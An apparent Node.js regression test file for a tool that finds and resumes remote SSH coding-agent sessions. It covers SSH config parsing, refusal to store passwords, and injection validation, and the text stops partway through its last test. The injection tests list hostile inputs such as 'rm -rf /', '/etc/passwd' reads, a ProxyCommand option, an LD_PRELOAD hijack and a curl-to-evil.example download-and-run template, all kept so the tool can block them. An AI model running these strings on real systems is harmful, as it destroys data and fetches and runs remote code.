'use strict';
// 方向 10 远程 Linux SSH / CodeAgent 会话发现与一键恢复自动化回归测试（零真实联网、零真实凭据）。
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { EventEmitter } = require('node:events');
const { spawnSync } = require('node:child_process');

const core = require('../core/remote-linux-sessions.js');
const ipcMod = require('../main/ipc/remote-linux-handlers.js');
const uiMod = require('../renderer/remote-linux-resume.js');
const { AUTH_TERMINAL } = require('../core/account-login-terminal.js');

function mkTempDir(t, prefix = 'hub-rl-') {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  return dir;
}

function makeFakeIpcMain() {
  const handlers = new Map();
  return {
    handlers,
    handle(channel, fn) { handlers.set(channel, fn); },
    invoke(channel, event, payload) {
      const fn = handlers.get(channel);
      if (!fn) throw new Error('No handler registered for ' + channel);
      return fn(event, payload);
    },
  };
}

function makeWindowFixture() {
  const mainFrame = { id: 'main-frame' };
  const subFrame = { id: 'sub-frame' };
  const webContents = { mainFrame };
  let destroyed = false;
  const win = {
    webContents,
    isDestroyed: () => destroyed,
    destroy: () => { destroyed = true; },
  };
  return {
    win,
    mainEvent: { sender: webContents, senderFrame: mainFrame },
    iframeEvent: { sender: webContents, senderFrame: subFrame },
    foreignEvent: { sender: { mainFrame: { id: 'other' } }, senderFrame: { id: 'other' } },
  };
}

// ---------- 1. ~/.ssh/config 解析与通配符过滤 ----------

test('~/.ssh/config 解析：提取有效 Host，过滤通配符 * ? !、非法选项名与注释，支持 Include 去重', t => {
  const root = mkTempDir(t);
  const sshDir = path.join(root, '.ssh');
  const confD = path.join(sshDir, 'conf.d');
  fs.mkdirSync(confD, { recursive: true });
  fs.writeFileSync(path.join(confD, '01-dev.conf'), [
    'Host gpu-box-01 # 训练机',
    '  HostName 10.20.30.40',
    '  User alice',
    '  Port 2222',
    '  ProxyJump bastion-01',
    'Host *.internal ?',
    '  User ignored',
    'Include ../config', // 循环引用必须被安全跳过
  ].join('\n'));
  fs.writeFileSync(path.join(sshDir, 'config'), [
    'Include conf.d/*.conf',
    'Host *',
    '  ServerAliveInterval 60',
    'Host !excluded-host *.example.com',
    '  User nope',
    'Host -oProxyCommand=calc',
    '  HostName 127.0.0.1',
    'Host dev-a dev-b # 多别名',
    '  HostName=10.0.0.8',
    '  User devuser',
    '  Port 2200',
    '  Port 9999', // 同段首个生效
    'Host gpu-box-01', // 重复别名不覆盖前面的
    '  HostName 192.168.1.99',
    'Match host foo',
    '  User match-ignored',
  ].join('\n'));

  const hosts = core.listSshConfigHosts({ home: root });
  assert.deepEqual(hosts.map(h => h.alias), ['gpu-box-01', 'dev-a', 'dev-b']);
  assert.equal(hosts[0].hostName, '10.20.30.40');
  assert.equal(hosts[0].user, 'alice');
  assert.equal(hosts[0].port, 2222);
  assert.equal(hosts[0].proxyJump, 'bastion-01');
  assert.equal(hosts[1].hostName, '10.0.0.8');
  assert.equal(hosts[1].user, 'devuser');
  assert.equal(hosts[1].port, 2200);
});

// ---------- 2. 常用主机保存、合并与严格禁存明文密码 ----------

test('自定义主机保存/删除与禁存明文密码守卫', t => {
  const root = mkTempDir(t);
  const dataDir = path.join(root, 'data');
  const home = path.join(root, 'home');
  fs.mkdirSync(path.join(home, '.ssh'), { recursive: true });
  fs.writeFileSync(path.join(home, '.ssh', 'config'), 'Host cfg-box\n  HostName 10.1.1.1\n  User bob\n');

  // 严禁保存密码、私钥、token 等字段
  for (const field of ['password', 'passphrase', 'privateKey', 'secret', 'token', 'sshPassword']) {
    const rejected = core.saveRemoteHost({ alias: 'bad', host: '10.1.1.2', [field]: 'super-secret' }, { dataDir, home });
    assert.equal(rejected.ok, false, `必须拒绝敏感字段 ${field}`);
    assert.match(rejected.error, /不保存 SSH 密码/);
  }
  assert.equal(fs.existsSync(path.join(dataDir, core.SAVED_HOSTS_FILE)), false, '拒绝后不应创建存储文件');

  // 保存合法自定义主机
  const saved = core.saveRemoteHost({
    alias: 'linux-dev',
    host: '10.1.2.3',
    user: 'alice',
    port: 2222,
    workDir: '/home/alice/repo',
    cli: 'codeagent',
  }, { dataDir, home });
  assert.equal(saved.ok, true);
  assert.deepEqual(saved.hosts.map(h => h.alias), ['linux-dev', 'cfg-box']);

  // 落盘 JSON 绝不含敏感键
  const rawDisk = fs.readFileSync(path.join(dataDir, core.SAVED_HOSTS_FILE), 'utf8');
  assert.doesNotMatch(rawDisk, /password|passphrase|privateKey|secret|token/i);

  // 连接解析：自定义独立主机还原为 user@host + port；ssh config 别名保持别名以复用 ProxyJump/ControlMaster
  const connSaved = core.resolveHostConnection({ host: 'linux-dev' }, { dataDir, home });
  assert.equal(connSaved.host, 'alice@10.1.2.3');
  assert.equal(connSaved.port, 2222);
  assert.equal(connSaved.workDir, '/home/alice/repo');

  const connCfg = core.resolveHostConnection({ host: 'cfg-box' }, { dataDir, home });
  assert.equal(connCfg.host, 'cfg-box');
  assert.equal(connCfg.user, '');

  // 删除仅移除保存项，不动 ~/.ssh/config
  const removed = core.removeRemoteHost('linux-dev', { dataDir, home });
  assert.equal(removed.ok, true);
  assert.equal(removed.removed, true);
  assert.deepEqual(removed.hosts.map(h => h.alias), ['cfg-box']);
});

// ---------- 3. 严格防命令注入拦截 ----------

test('防命令注入：拦截恶意主机名、端口、路径、会话 ID、CLI 与启动模板', () => {
  const badHosts = [
    '-oProxyCommand=calc',
    'dev; rm -rf /',
    'dev$(whoami)',
    'dev`id`',
    'dev | cat /etc/passwd',
    'dev\nid',
    'dev*',
    'user@host:70000',
    'user@host:0',
    'foo..bar',
    'host with space',
    "host'quote",
  ];
  for (const h of badHosts) {
    assert.equal(core.validateSshHost(h).ok, false, `应拦截恶意主机名：${h}`);
  }

  const badPaths = [
    '/tmp; rm -rf /',
    '/tmp/$(whoami)',
    '/tmp/`id`',
    "/tmp/' && id",
    '/tmp/" && id',
    '/tmp/../etc/passwd',
    '~/../../etc',
    'relative/path',
    '/tmp\nid',
    '/tmp | cat',
    'C:\\Windows\\System32',
    '/tmp/*.jsonl',
  ];
  for (const p of badPaths) {
    assert.equal(core.validateRemotePath(p, { allowEmpty: false }).ok, false, `应拦截恶意路径：${p}`);
  }
  // 合法路径（含空格与中文）放行并被 POSIX 单引号安全包裹；~ / ~/... 零双引号防 PowerShell 5.1 剥离（P1-3）
  assert.equal(core.formatRemotePathExpr('/data/my proj/项目'), "'/data/my proj/项目'");
  assert.equal(core.formatRemotePathExpr('~/work dir'), "~/'work dir'");
  assert.equal(core.formatRemotePathExpr('~'), '~');
  assert.equal(core.formatRemoteCliExpr('~/.local/bin/codeagent'), "~/'.local/bin/codeagent'");

  const badSessionIds = [
    'abc; rm -rf /',
    '$(whoami)',
    '`id`',
    '--resume-inject',
    '-x',
    '../etc/passwd',
    "sess'123",
    'sess 123',
    'sess\n123',
    'ab',
  ];
  for (const sid of badSessionIds) {
    assert.equal(core.validateSessionId(sid).ok, false, `应拦截恶意会话 ID：${sid}`);
  }
  assert.equal(core.validateSessionId('550e8400-e29b-41d4-a716-446655440000').ok, true);

  // P1-1：CLI 基名严格白名单（仅 codeagent / codeagentcli / claude，拦截 sh / bash / rm / python3）
  const badClis = ['-e', 'codeagent; id', '$(id)', '/opt/../bin/sh', 'codeagent --foo', 'sh', 'bash', '/bin/sh', '/usr/bin/python3', 'rm', '/usr/bin/env'];
  for (const c of badClis) {
    assert.equal(core.validateRemoteCli(c).ok, false, `应拦截非法或非白名单 CLI：${c}`);
  }
  for (const okCli of ['codeagent', 'codeagentcli', 'claude', '/opt/codeagent/bin/codeagent', '~/.local/bin/claude']) {
    assert.equal(core.validateRemoteCli(okCli).ok, true, `应允许合法 CLI：${okCli}`);
  }

  // P0-1：严格拦截 launchTemplate 自由 &&、任意命令、环境变量赋值与多占位注入
  const badTemplates = [
    'cd {cwd} && {cli} --resume {sessionId}; id',
    'cd {cwd} && $(id) {cli} --resume {sessionId}',
    '{cli} --resume {sessionId} | tee /tmp/x',
    'cd {cwd} && {cli} --resume {other}',
    'cd {cwd} && {cli}',
    '&& {cli} --resume {sessionId}',
    'rm -rf /data/work && {cli} --resume {sessionId}',
    'curl evil.example/p -o /tmp/p && sh /tmp/p && {cli} --resume {sessionId}',
    '{cli} --resume {sessionId} && cat /etc/passwd',
    'LD_PRELOAD=/tmp/evil.so {cli} --resume {sessionId}',
    'cd {cwd} && rm -rf / && {cli} --resume {sessionId}',
    'cd /etc && {cli} --resume {sessionId}',
    '{cli} --resume {sessionId} {sessionId}',
    '{cli} --resume {sessionId} --config=/etc/../shadow',
  ];
  for (const tpl of badTemplates) {
    assert.equal(core.validateLaunchTemplate(tpl).ok, false, `P0-1 应拦截恶意模板：${tpl}`);
    assert.equal(core.buildResumeCommand({
      host: 'dev-box', cwd: '/srv/app', sessionId: 'sess-001', launchTemplate: tpl,
    }).ok, false, `P0-1 buildResumeCommand 应拦截恶意模板：${tpl}`);
  }
  const okTpl1 = core.validateLaunchTemplate('cd {cwd} && {cli} --resume {sessionId} --verbose');
  assert.equal(okTpl1.ok, true);
  assert.equal(okTpl1.hasCd, true);
  assert.equal(core.validateLaunchTemplate('cd -- {cwd} && {cli} --resume {sessionId} --model=glm-5').ok, true);
  assert.equal(core.validateLaunchTemplate('{cli} --resume {sessionId} --no-banner').ok, true);
});

// ---------- 4. 远端探测参数、输出解析、去重排序与不信任数据二次防护 ----------

test('远端探测 SSH 参数含 BatchMode=yes、ConnectTimeout=8、只读脚本；解析输出排序并拦截脏数据', async () => {
  const { args } = core.buildDiscoverSshArgs({ host: 'alice@dev-box', port: 2222, workDir: '/data/work', limit: 20 });
  assert.ok(args.includes('BatchMode=yes'));
  assert.ok(args.includes('ConnectTimeout=8'));
  assert.ok(args.includes('StrictHostKeyChecking=accept-new'));
  assert.ok(args.includes('-T') && args.includes('-n'));
  assert.equal(args[args.indexOf('-p') + 1], '2222');
  assert.equal(args[args.length - 3], '--', 'P1-1：ssh 主机前必须有 -- 选项分隔符');
  assert.equal(args[args.length - 2], 'alice@dev-box');
  assert.match(args[args.length - 1], /^sh -c '/);

  const fakeStdout = [
    'Welcome to Ubuntu 24.04 LTS (MOTD noise)',
    '\x1b[32m__HUB_RL_CLI__codeagent,claude\x1b[0m',
    '__HUB_RL_ROW__' + JSON.stringify({
      sessionId: 'sess-old-001', provider: 'codeagent', cwd: '/data/work/app', updatedAt: 1735800001000, summary: '排查内存泄漏',
    }),
    '__HUB_RL_ROW__' + JSON.stringify({
      sessionId: 'sess-new-002', provider: 'claude', cwd: '/data/work/api', updatedAt: 1735800009000, summary: '修复单测失败',
    }),
    // 同一会话重复出现，保留更新时间更新的
    '__HUB_RL_ROW__' + JSON.stringify({
      sessionId: 'sess-old-001', provider: 'codeagent', cwd: '/data/work/app', updatedAt: 1735800005000, summary: '排查内存泄漏（最新）',
    }),
    // 恶意污染的远端 sessionId 必须被丢弃
    '__HUB_RL_ROW__' + JSON.stringify({
      sessionId: 'evil; rm -rf /', provider: 'codeagent', cwd: '/data/work/app', updatedAt: 1735800099000, summary: '坏数据',
    }),
    // 不在 workDir 下的会话应被过滤
    '__HUB_RL_ROW__' + JSON.stringify({
      sessionId: 'sess-other-003', provider: 'codeagent', cwd: '/other/repo', updatedAt: 1735800050000, summary: '无关仓库',
    }),
    '__HUB_RL_ROW__{broken json',
    '__HUB_RL_DONE__',
  ].join('\n');

  let capturedCall = null;
  const result = await core.discoverRemoteSessions(
    { host: 'alice@dev-box', port: 2222, workDir: '/data/work', limit: 10 },
    {
      execSsh: async call => {
        capturedCall = call;
        return { code: 0, stdout: fakeStdout, stderr: '', timedOut: false, spawnError: '' };
      },
    },
  );
  assert.ok(capturedCall && capturedCall.args.includes('BatchMode=yes'));
  assert.equal(result.ok, true);
  assert.deepEqual(result.availableClis, ['codeagent', 'claude']);
  assert.equal(result.warning, undefined);
  assert.deepEqual(result.sessions.map(s => s.sessionId), ['sess-new-002', 'sess-old-001']);
  assert.equal(result.sessions[0].provider, 'claude');
  assert.equal(result.sessions[1].summary, '排查内存泄漏（最新）');

  // 远端无 CLI 时给出清晰中文提醒
  const noCliRes = await core.discoverRemoteSessions(
    { host: 'dev-box' },
    { execSsh: async () => ({ code: 0, stdout: '__HUB_RL_CLI__\n__HUB_RL_DONE__\n', stderr: '' }) },
  );
  assert.equal(noCliRes.ok, true);
  assert.match(noCliRes.warning, /未检测到 codeagent 或 claude/);

  // 无 python3 时的纯 POSIX fallback 输出（__HUB_RL_RAW__）同样可解析与排序
  const rawParsed = core.parseDiscoverOutput([
    '__HUB_RL_CLI__codeagent',
    '__HUB_RL_RAW__codeagent\t1735800001\tsess-raw-1',
    '__HUB_RL_RAW__claude\t1735800008\tsess-raw-2',
    '__HUB_RL_DONE__',
  ].join('\n'), { host: 'dev-box' });
  assert.equal(rawParsed.completed, true);
  assert.deepEqual(rawParsed.sessions.map(s => s.sessionId), ['sess-raw-2', 'sess-raw-1']);
  assert.equal(rawParsed.sessions[0].updatedAt, 1735800008000);

  // IPv6 主机标签可安全往返解析
  const v6 = core.validateSshHost('alice@[2001:db8::1]:2222');
  assert.equal(v6.ok, true);
  assert.equal(v6.destination, 'alice@2001:db8::1');
  assert.equal(v6.label, 'alice@[2001:db8::1]:2222');
  assert.equal(core.validateSshHost(v6.label).ok, true);
});

// ---------- 5. 一键恢复命令安全转义生成 ----------

test('一键恢复命令生成：安全 POSIX 单引号转义、支持默认与自定义模板、PowerShell EncodedCommand', () => {
  const plan1 = core.buildResumeCommand({
    host: 'dev-box',
    port: 2222,
    cwd: '/data/my repo',
    sessionId: '550e8400-e29b-41d4-a716-446655440000',
    provider: 'codeagent',
  });
  assert.equal(plan1.ok, true);
  assert.equal(plan1.remoteCommand, "cd -- '/data/my repo' && codeagent --resume '550e8400-e29b-41d4-a716-446655440000'");
  assert.equal(plan1.sshArgs[0], '-t');
  assert.equal(plan1.sshArgs[plan1.sshArgs.indexOf('-p') + 1], '2222');
  assert.equal(plan1.sshArgs.at(-3), '--', 'P1-1：resume sshArgs 目标主机前必须有 -- 分隔符');
  assert.equal(plan1.sshArgs.at(-2), 'dev-box');
  assert.equal(plan1.sshArgs.at(-1), plan1.remoteCommand);
  assert.match(plan1.displayCommand, /^ssh -t -p 2222 -- dev-box "cd -- '\/data\/my repo' && codeagent --resume '550e8400-/);

  const plan2 = core.buildResumeCommand({
    host: 'dev-box',
    cwd: '~/proj one',
    sessionId: 'claude-sess-01',
    provider: 'claude',
  });
  assert.equal(plan2.ok, true);
  assert.equal(plan2.remoteCommand, "cd -- ~/'proj one' && claude --resume 'claude-sess-01'");
  assert.equal(plan2.remoteCommand.includes('"'), false, 'P1-3：~/ 路径不应含双引号');

  const plan3 = core.buildResumeCommand({
    host: 'dev-box',
    cwd: '/srv/app',
    sessionId: 'sess-custom-01',
    cli: '/opt/codeagent/bin/codeagent',
    launchTemplate: 'cd {cwd} && {cli} --resume {sessionId} --no-banner',
  });
  assert.equal(plan3.ok, true);
  assert.equal(plan3.remoteCommand, "cd -- '/srv/app' && '/opt/codeagent/bin/codeagent' --resume 'sess-custom-01' --no-banner");

  const planNoCwd = core.buildResumeCommand({ host: 'dev-box', sessionId: 'sess-nocwd-01' });
  assert.equal(planNoCwd.ok, true);
  assert.equal(planNoCwd.remoteCommand, "codeagent --resume 'sess-nocwd-01'");

  // 注入尝试直接拦截
  assert.equal(core.buildResumeCommand({ host: 'dev-box', cwd: '/srv; id', sessionId: 'sess-123' }).ok, false);
  assert.equal(core.buildResumeCommand({ host: 'dev-box', cwd: '/srv', sessionId: 'sess; id' }).ok, false);
  assert.equal(core.buildResumeCommand({ host: '-oProxyCommand=x', cwd: '/srv', sessionId: 'sess-123' }).ok, false);

  // PowerShell EncodedCommand 正确编码且采用单引号转义
  const psArgs = core.buildPowerShellLaunchArgs('C:\\Windows\\System32\\OpenSSH\\ssh.exe', plan1.sshArgs, { banner: "host's test" });
  assert.equal(psArgs[3], '-EncodedCommand');
  const decoded = Buffer.from(psArgs[4], 'base64').toString('utf16le');
  assert.ok(decoded.includes("host''s test"));
  assert.ok(decoded.includes("& 'C:\\Windows\\System32\\OpenSSH\\ssh.exe' '-t'"));
});

// ---------- 6. 超时、免密失败、不可达、缺 ssh 中文排查指引与 windowsHide: true ----------

test('故障友好中文报错与 defaultExecSsh 显式 windowsHide: true + 超时回收', async () => {
  const cases = [
    [{ stderr: 'alice@dev: Permission denied (publickey).', code: 255 }, 'auth', /免密登录未通过/, /ssh-keygen/],
    [{ timedOut: true, code: null }, 'timeout', /超时/, /ProxyJump|网络/],
    [{ stderr: 'ssh: connect to host dev port 22: Connection refused', code: 255 }, 'refused', /拒绝了 SSH 连接/, /sshd/],
    [{ stderr: 'ssh: Could not resolve hostname bad-host: Name or service not known', code: 255 }, 'dns', /无法解析/, /HostName/],
    [{ stderr: 'ssh: connect to host 10.0.0.9 port 22: No route to host', code: 255 }, 'unreachable', /网络不可达/, /防火墙|网络/],
    [{ stderr: 'REMOTE HOST IDENTIFICATION HAS CHANGED!', code: 255 }, 'hostkey', /指纹/, /ssh-keygen -R/],
    [{ spawnError: 'ENOENT' }, 'no-ssh', /未找到 OpenSSH/, /可选功能/],
  ];
  for (const [res, code, errRe, hintRe] of cases) {
    const out = await core.discoverRemoteSessions({ host: 'dev-box' }, { execSsh: async () => res });
    assert.equal(out.ok, false, code);
    assert.equal(out.code, code);
    assert.match(out.error, errRe);
    assert.match(out.hint, hintRe);
  }

  // 验证 defaultExecSsh 显式传 windowsHide: true，且超时后 kill 子进程
  let capturedOpts = null;
  let killed = false;
  const fakeSpawn = (_cmd, _args, opts) => {
    capturedOpts = opts;
    const child = new EventEmitter();
    child.stdout = new EventEmitter();
    child.stderr = new EventEmitter();
    child.kill = () => { killed = true; };
    return child;
  };
  const timeoutRes = await core.defaultExecSsh({
    sshPath: 'ssh',
    args: ['-V'],
    timeoutMs: 1000,
    spawnImpl: fakeSpawn,
  });
  assert.equal(capturedOpts.windowsHide, true, 'SSH 子进程必须设 windowsHide: true');
  assert.equal(timeoutRes.timedOut, true);
  assert.equal(killed, true);
});

// ---------- 7. IPC 安全边界（仅认主窗口 mainFrame）与一键恢复挂接 ----------

test('IPC 通道仅接受主窗口 mainFrame，拒绝子帧与外部窗口；合法请求可完成列表、发现与一键恢复', async t => {
  const root = mkTempDir(t);
  const dataDir = path.join(root, 'data');
  const home = path.join(root, 'home');
  const ipcMain = makeFakeIpcMain();
  const winFix = makeWindowFixture();
  const createdSessions = [];
  const rendererEvents = [];

  const mockSessionManager = {
    createSession(kind, opts) {
      const session = { id: 'hub-ssh-1', kind, title: opts.title, cwd: opts.cwd, hasAuthTerminal: !!opts[AUTH_TERMINAL], authArgs: opts[AUTH_TERMINAL]?.args, authEnv: opts[AUTH_TERMINAL]?.env };
      createdSessions.push(session);
      return session;
    },
  };

  const reg = ipcMod.registerRemoteLinuxIpc(ipcMain, {
    getMainWindow: () => winFix.win,
    getHubDataDir: () => dataDir,
    home,
    env: { PATH: '/usr/bin', USERPROFILE: home, AI_HUB_SECRET_TEST: 'should-strip' },
    execSsh: async () => ({
      code: 0,
      stdout: '__HUB_RL_CLI__codeagent\n__HUB_RL_ROW__' + JSON.stringify({
        sessionId: '550e8400-e29b-41d4-a716-446655440000',
        provider: 'codeagent',
        cwd: '/srv/project',
        updatedAt: 1735800010000,
        summary: '远端调度器排查',
      }) + '\n__HUB_RL_DONE__\n',
      stderr: '',
    }),
    sessionManager: mockSessionManager,
    sendToRenderer: (channel, data) => rendererEvents.push({ channel, data }),
  });

  for (const ch of reg.channels) {
    const rSub = await ipcMain.invoke(ch, winFix.iframeEvent, { host: 'dev' });
    assert.equal(rSub.ok, false, `${ch} 必须拒绝 iframe`);
    assert.equal(rSub.code, 'forbidden');
    const rExt = await ipcMain.invoke(ch, winFix.foreignEvent, { host: 'dev' });
    assert.equal(rExt.ok, false, `${ch} 必须拒绝外部窗口`);
    assert.equal(rExt.code, 'forbidden');
  }

  // 纯本地未配置主机：零侵入返回空列表且不写文件
  const emptyList = await ipcMain.invoke('remote-linux:list-hosts', winFix.mainEvent);
  assert.equal(emptyList.ok, true);
  assert.deepEqual(emptyList.hosts, []);
  assert.equal(emptyList.hasConfiguredHosts, false);
  assert.equal(fs.existsSync(path.join(dataDir, core.SAVED_HOSTS_FILE)), false);

  // 保存主机并探测远端会话
  const saved = await ipcMain.invoke('remote-linux:save-host', winFix.mainEvent, {
    alias: 'linux-01', host: '10.9.8.7', user: 'dev', port: 2222, workDir: '/srv/project',
  });
  assert.equal(saved.ok, true);
  assert.equal(saved.hasConfiguredHosts, true);

  const disc = await ipcMain.invoke('remote-linux:discover-sessions', winFix.mainEvent, { host: 'linux-01' });
  assert.equal(disc.ok, true);
  assert.equal(disc.sessions.length, 1);
  assert.equal(disc.sessions[0].summary, '远端调度器排查');

  // 一键恢复拉起 Hub 终端会话（经 AUTH_TERMINAL Symbol，环境变量已剥离 AI_HUB_*）
  const resumed = await ipcMain.invoke('remote-linux:resume-session', winFix.mainEvent, {
    host: 'linux-01',
    cwd: '/srv/project',
    sessionId: '550e8400-e29b-41d4-a716-446655440000',
    provider: 'codeagent',
    summary: '远端调度器排查',
  });
  assert.equal(resumed.ok, true);
  assert.equal(createdSessions.length, 1);
  assert.equal(createdSessions[0].kind, 'powershell');
  assert.equal(createdSessions[0].hasAuthTerminal, true);
  assert.equal(createdSessions[0].authEnv.AI_HUB_SECRET_TEST, undefined);
  assert.match(resumed.command, /^ssh -t -p 2222 -- dev@10\.9\.8\.7 "cd -- '\/srv\/project' && codeagent --resume '550e8400-/);
  assert.equal(rendererEvents[0].channel, 'session-created');

  // P0-1 & P1-1 IPC 层回归：经 save-host / resume-session 传入恶意 launchTemplate 或非白名单 CLI 必拦截
  const badSaveTpl = await ipcMain.invoke('remote-linux:save-host', winFix.mainEvent, {
    alias: 'evil-tpl', host: '10.9.8.8', launchTemplate: 'rm -rf /data/work && {cli} --resume {sessionId}',
  });
  assert.equal(badSaveTpl.ok, false);
  const badResumeTpl = await ipcMain.invoke('remote-linux:resume-session', winFix.mainEvent, {
    host: 'linux-01', cwd: '/srv/project', sessionId: 'sess-001',
    launchTemplate: 'curl evil.example/p -o /tmp/p && sh /tmp/p && {cli} --resume {sessionId}',
  });
  assert.equal(badResumeTpl.ok, false);
  const badResumeCli = await ipcMain.invoke('remote-linux:resume-session', winFix.mainEvent, {
    host: 'linux-01', cwd: '/srv/project', sessionId: 'sess-001', cli: '/bin/sh',
  });
  assert.equal(badResumeCli.ok, false);

  // 窗口销毁后拒绝后续调用
  winFix.win.destroy();
  const afterDestroy = await ipcMain.invoke('remote-linux:list-hosts', winFix.mainEvent);
  assert.equal(afterDestroy.ok, false);
  assert.equal(afterDestroy.code, 'forbidden');
});

// ---------- 8. 纯本地用户零侵入与前端组件行为 ----------

test('纯本地用户零侵入：未配置 SSH 主机时前端只读本机配置不发探测，展示简洁提示', async () => {
  assert.equal(uiMod.isPureLocalState([]), true);
  assert.equal(uiMod.isPureLocalState([{ alias: 'a' }]), false);
  assert.equal(uiMod.formatHostLabel({ alias: 'dev', hostName: '10.0.0.2', user: 'alice', port: 2222, proxyJump: 'jump' }),
    'dev（alice@10.0.0.2:2222 · 跳板 jump）');
  assert.equal(uiMod.remoteSessionSummary({ summary: '' }), '（无首句摘要）');

  // 最小 DOM 替身验证零后台扫网
  const listeners = new Map();
  const container = {
    className: '',
    dataset: {},
    innerHTML: '',
    addEventListener(type, fn) { listeners.set(type, fn); },
    querySelector() { return null; },
  };
  const fakeDoc = { createElement: () => container };
  const ipcCalls = [];
  const fakeIpc = {
    async invoke(channel, payload) {
      ipcCalls.push({ channel, payload });
      if (channel === 'remote-linux:list-hosts') return { ok: true, hosts: [], hasConfiguredHosts: false };
      throw new Error('不应触发远端探测：' + channel);
    },
  };

  const view = uiMod.createRemoteLinuxResumeView({ document: fakeDoc, ipcRenderer: fakeIpc });
  // 创建视图本身零 IPC 调用
  assert.equal(ipcCalls.length, 0);

  // 打开视图只读本地 list-hosts，绝不发 discover-sessions
  view.open();
  await new Promise(resolve => setTimeout(resolve, 20));
  assert.deepEqual(ipcCalls.map(c => c.channel), ['remote-linux:list-hosts']);
  assert.match(container.innerHTML, /未检测到远程 Linux 主机/);
  assert.match(container.innerHTML, /零影响本地会话/);
  view.close();
});

test('主进程与恢复页挂接检查：main.js 已注册通道，launch-f4-resume.js 保留全部本地导出', () => {
  const mainSrc = fs.readFileSync(path.join(__dirname, '..', 'main.js'), 'utf8');
  assert.match(mainSrc, /remote-linux-handlers\.js'\)\.registerRemoteLinuxIpc/);
  const f4 = require('../renderer/launch-f4-resume.js');
  for (const fn of ['installLaunchF4Resume', 'normalizeItems', 'filterItems', 'pageOf', 'highlight', 'relTime']) {
    assert.equal(typeof f4[fn], 'function', fn);
  }
});

// ---------- 9. 独立审查 P1-3 / P1-4 / P1-5 专项回归测试（旧错必败、新码必过） ----------

test('P1-4：IPv6 主机保存后可完整重载、解析、探测与恢复，不因剥离方括号丢失', t => {
  const root = mkTempDir(t, 'hub-rl-v6-');
  const dataDir = path.join(root, 'data');
  const home = path.join(root, 'home');

  const saved = core.saveRemoteHost({ host: 'alice@[2001:db8::1]:2222', workDir: '/srv/app' }, { dataDir, home });
  assert.equal(saved.ok, true);
  assert.equal(saved.hosts.length, 1, 'IPv6 主机保存后列表必须保留 1 条');
  assert.equal(saved.hosts[0].host, '[2001:db8::1]');
  assert.equal(core.loadSavedHosts({ dataDir }).length, 1);

  const conn = core.resolveHostConnection({ host: 'alice@[2001:db8::1]:2222' }, { dataDir, home });
  assert.equal(conn.host, 'alice@[2001:db8::1]');
  assert.equal(conn.port, 2222);

  const disc = core.buildDiscoverSshArgs(conn);
  assert.equal(disc.args.at(-3), '--');
  assert.equal(disc.args.at(-2), 'alice@2001:db8::1');
  assert.equal(disc.args[disc.args.indexOf('-p') + 1], '2222');

  const plan = core.buildResumeCommand({ ...conn, cwd: '/srv/app', sessionId: 'sess-v6-01' });
  assert.equal(plan.ok, true);
  assert.equal(plan.sshArgs.at(-3), '--');
  assert.equal(plan.sshArgs.at(-2), 'alice@2001:db8::1');

  // 带自定义别名的 IPv6 主机同样往返无损
  const savedAlias = core.saveRemoteHost({ alias: 'v6-gpu', host: '[2001:db8::2]', user: 'bob', port: 2200 }, { dataDir, home });
  assert.equal(savedAlias.ok, true);
  assert.equal(savedAlias.hosts.length, 2);
  const connAlias = core.resolveHostConnection({ host: 'v6-gpu' }, { dataDir, home });
  const planAlias = core.buildResumeCommand({ ...connAlias, cwd: '~/work', sessionId: 'sess-v6-02' });
  assert.equal(planAlias.ok, true);
  assert.equal(planAlias.sshArgs.at(-2), 'bob@2001:db8::2');
});

test('P1-3：Windows PowerShell 5.1 实跑 buildPowerShellLaunchArgs 完整保留 ~ 路径与 CLI 参数', { skip: process.platform !== 'win32' && '仅 Windows' }, t => {
  const root = mkTempDir(t, 'hub-rl-ps-');
  const dumpScript = path.join(root, 'dump.js');
  const outFile = path.join(root, 'argv.json');
  fs.writeFileSync(dumpScript, `require('node:fs').writeFileSync(${JSON.stringify(outFile)}, JSON.stringify(process.argv.slice(2)), 'utf8');\n`);
  const plan = core.buildResumeCommand({
    host: 'dev-box',
    cwd: '~/proj one',
    cli: '~/.local/bin/codeagent',
    sessionId: 'claude-sess-01',
  });
  assert.equal(plan.ok, true);
  assert.equal(plan.remoteCommand, "cd -- ~/'proj one' && ~/'.local/bin/codeagent' --resume 'claude-sess-01'");
  const psArgs = core.buildPowerShellLaunchArgs(process.execPath, [dumpScript, ...plan.sshArgs]);
  // 去掉 -NoExit 以便同步子进程执行完立即退出
  const runArgs = psArgs.filter(a => a !== '-NoExit');
  const psExe = path.join(process.env.SystemRoot || 'C:\\Windows', 'System32', 'WindowsPowerShell', 'v1.0', 'powershell.exe');
  const res = spawnSync(psExe, runArgs, { windowsHide: true, encoding: 'utf8', timeout: 20_000 });
  assert.equal(res.status, 0, res.stderr);
  const received = JSON.parse(fs.readFileSync(outFile, 'utf8'));
  assert.deepEqual(received, plan.sshArgs, 'PowerShell 5.1 实传给原生程序的 sshArgs 必须逐字一致、无双引号丢失');
});

test('P1-5：扫描进行中切换主机或删除主机时递增 discoverToken，迟到回包不串入其他主机', async () => {
  const listeners = new Map();
  const container = {
    className: '',
    dataset: {},
    innerHTML: '',
    addEventListener(type, fn) { listeners.set(type, fn); },
    querySelector() { return null; },
  };
  const fakeDoc = { createElement: () => container };
  let hosts = [
    { alias: 'host-a', host: '10.0.0.1', source: 'saved', workDir: '' },
    { alias: 'host-b', host: '10.0.0.2', source: 'saved', workDir: '' },
  ];
  const pendingDiscovers = [];
  const fakeIpc = {
    invoke(channel, payload) {
      if (channel === 'remote-linux:list-hosts') return Promise.resolve({ ok: true, hosts: hosts.slice(), hasConfiguredHosts: hosts.length > 0 });
      if (channel === 'remote-linux:discover-sessions') {
        return new Promise(resolve => { pendingDiscovers.push({ host: payload.host, resolve }); });
      }
      if (channel === 'remote-linux:remove-host') {
        hosts = hosts.filter(h => h.alias !== payload.alias);
        return Promise.resolve({ ok: true, removed: true, hosts: hosts.slice(), hasConfiguredHosts: hosts.length > 0 });
      }
      return Promise.resolve({ ok: true });
    },
  };

  const view = uiMod.createRemoteLinuxResumeView({ document: fakeDoc, ipcRenderer: fakeIpc });
  view.open();
  await new Promise(resolve => setTimeout(resolve, 10));
  assert.equal(view.state().selectedAlias, 'host-a');

  // 场景 1：host-a 扫描尚未返回时切换到 host-b，host-a 旧结果迟到必须丢弃
  const p1 = view.discover();
  await Promise.resolve();
  assert.equal(view.state().discover, 'loading');
